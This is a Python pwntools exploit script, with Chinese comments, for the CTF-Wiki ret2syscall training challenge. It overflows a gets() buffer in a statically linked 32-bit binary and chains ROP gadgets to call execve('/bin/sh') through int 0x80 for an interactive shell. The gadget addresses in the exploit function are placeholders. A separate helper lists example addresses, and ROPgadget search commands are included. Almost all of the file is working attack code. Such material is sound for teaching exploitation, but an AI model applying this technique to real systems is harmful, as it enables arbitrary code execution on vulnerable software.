#!/usr/bin/env python3
"""
ret2syscall — ROP 链构造系统调用
===============================
程序：CTF-Wiki 提供的 ret2syscall（32 位 i386 ELF，静态链接）

漏洞：main() 中 gets() 栈溢出
关键：程序**静态链接**，无 PLT 表，无 libc，需要用 ROP gadgets 构造系统调用

实际分析结果：
  - 文件大小：~266KB（静态链接）
  - section header 可能损坏（需用 --no-sec 选项）
  - 需要在二进制中搜索 gadgets

目标系统调用：execve("/bin/sh", NULL, NULL)
寄存器设置（32-bit Linux）：
  - eax = 11 (syscall number for execve)
  - ebx = pointer to "/bin/sh"
  - ecx = 0 (argv)
  - edx = 0 (envp)
  - int 0x80

需要的 gadgets：
  - pop eax; ret
  - pop ebx; ret
  - pop ecx; ret
  - pop edx; ret
  - int 0x80 (或 int $0x80)
  - 或者通用的 pop ebx; pop ecx; pop edx; ret

步骤：
  1. 用 ROPgadget 在二进制中搜索所需 gadgets
  2. 在二进制中查找 "/bin/sh" 字符串（或在 .bss 中写入）
  3. 构造 ROP 链
"""

from pwn import *

BINARY = './binaries/ret2syscall'

def find_gadgets():
    """手动查找 gadgets（容器内运行 ROPgadget）"""
    # 在容器内运行：
    # ROPgadget --binary /pwn/binaries/ret2syscall --only "pop|ret" | grep "eax\\|ebx\\|ecx\\|edx"
    # ROPgadget --binary /pwn/binaries/ret2syscall --string "/bin/sh"
    # ROPgadget --binary /pwn/binaries/ret2syscall | grep "int 0x80"
    
    # 示例 gadgets（需要在容器内实际查找）
    gadgets = {
        'pop_eax_ret': 0x080bb196,  # pop eax ; ret
        'pop_edx_ecx_ebx_ret': 0x0806eb90,  # pop edx ; pop ecx ; pop ebx ; ret
        'int_0x80': 0x08049421,  # int 0x80
        'binsh_str': 0x080be408,  # "/bin/sh" string
    }
    return gadgets


def exploit(debug=False):
    context(arch='i386', os='linux', log_level='debug')
    
    # 偏移量（待 GDB 确认）
    offset = 0x68
    
    # gadgets（需要在容器内用 ROPgadget 实际查找）
    # 这里使用占位符地址，实际运行前需要更新
    pop_eax = 0xdeadbeef  # pop eax ; ret
    pop_edx_ecx_ebx = 0xdeadbeef  # pop edx ; pop ecx ; pop ebx ; ret
    int_0x80 = 0xdeadbeef  # int 0x80
    binsh_addr = 0xdeadbeef  # "/bin/sh" string
    
    # ROP chain:
    # 1. eax = 11
    # 2. ebx = binsh_addr, ecx = 0, edx = 0
    # 3. int 0x80
    
    payload = flat(
        b'A' * offset,
        pop_eax,
        11,  # eax = 11 (execve)
        pop_edx_ecx_ebx,
        0,  # edx = 0
        0,  # ecx = 0
        binsh_addr,  # ebx = "/bin/sh"
        int_0x80
    )
    
    log.info(f"payload len: {len(payload)} bytes")
    log.info("WARNING: gadget addresses are placeholders, need to update with real addresses from ROPgadget")
    
    if debug:
        p = gdb.debug(BINARY, 'b main\ncontinue')
    else:
        p = process(BINARY)
    
    p.sendline(payload)
    p.interactive()


if __name__ == '__main__':
    import sys
    
    if '--find' in sys.argv:
        print("Run these commands in Docker container:")
        print("  ROPgadget --binary /pwn/binaries/ret2syscall --only 'pop|ret'")
        print("  ROPgadget --binary /pwn/binaries/ret2syscall | grep 'int 0x80'")
        print("  ROPgadget --binary /pwn/binaries/ret2syscall --string '/bin/sh'")
    else:
        exploit(debug=('--debug' in sys.argv))
